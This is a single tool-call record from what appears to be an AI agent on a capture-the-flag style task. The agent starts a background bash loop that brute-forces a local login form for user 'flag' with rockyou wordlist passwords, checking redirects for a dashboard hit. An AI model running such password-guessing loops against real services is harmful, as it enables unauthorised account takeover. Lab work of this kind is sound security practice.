# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"nohup bash -c 'for p in $(head -3000 /tmp/rockyou.txt); do loc=$(curl -s -o /dev/null -w \"%{redirect_url}\" -X POST -d \"username=flag\u0026user_id=10001\u0026password=$p\" http://127.0.0.1:32842/password/flag); case \"$loc\" in *dashboard*) echo \"HIT:$p\"; break;; esac; done; echo FINISHED' \u003e /tmp/pw_brute2.log 2\u003e\u00261 \u0026 echo started","timeout":10},"identifier":"brute_flag_pw_v2"}
```

